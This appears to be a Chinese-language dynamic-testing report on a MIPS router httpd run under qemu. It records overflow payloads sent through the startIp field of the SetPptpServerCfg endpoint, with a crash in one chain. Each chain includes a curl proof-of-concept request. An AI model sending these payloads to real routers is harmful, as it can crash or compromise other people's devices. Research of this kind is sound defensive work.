# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 2 · `formSetPPTPServer` → sprintf[fmt]

- 结论：**动态崩溃**
- 源：websGetVar(startIp) · via `v10` · 端点 `SetPptpServerCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `startIp` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `startIp` = `A.BBBBBBBBBBBB…（200B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetPptpServerCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "startIp=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.B.C.D"
```

## 链 3 · `formSetPPTPServer` → sprintf[fmt]

- 结论：**未打出崩溃**
- 源：websGetVar(startIp) · via `v11` · 端点 `SetPptpServerCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `startIp` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `startIp` = `A.BBBBBBBBBBBB…（200B）` | 未崩溃 |  |
| `startIp` = `A.B.CCCCCCCCCC…（512B）` | 未崩溃 |  |
| `startIp` = `A.B.C.DDDDDDDD…（1024B）` | 未崩溃 |  |
| `startIp` = `EEEEEEEEEEEEEE…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetPptpServerCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "startIp=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.B.C.D"
```

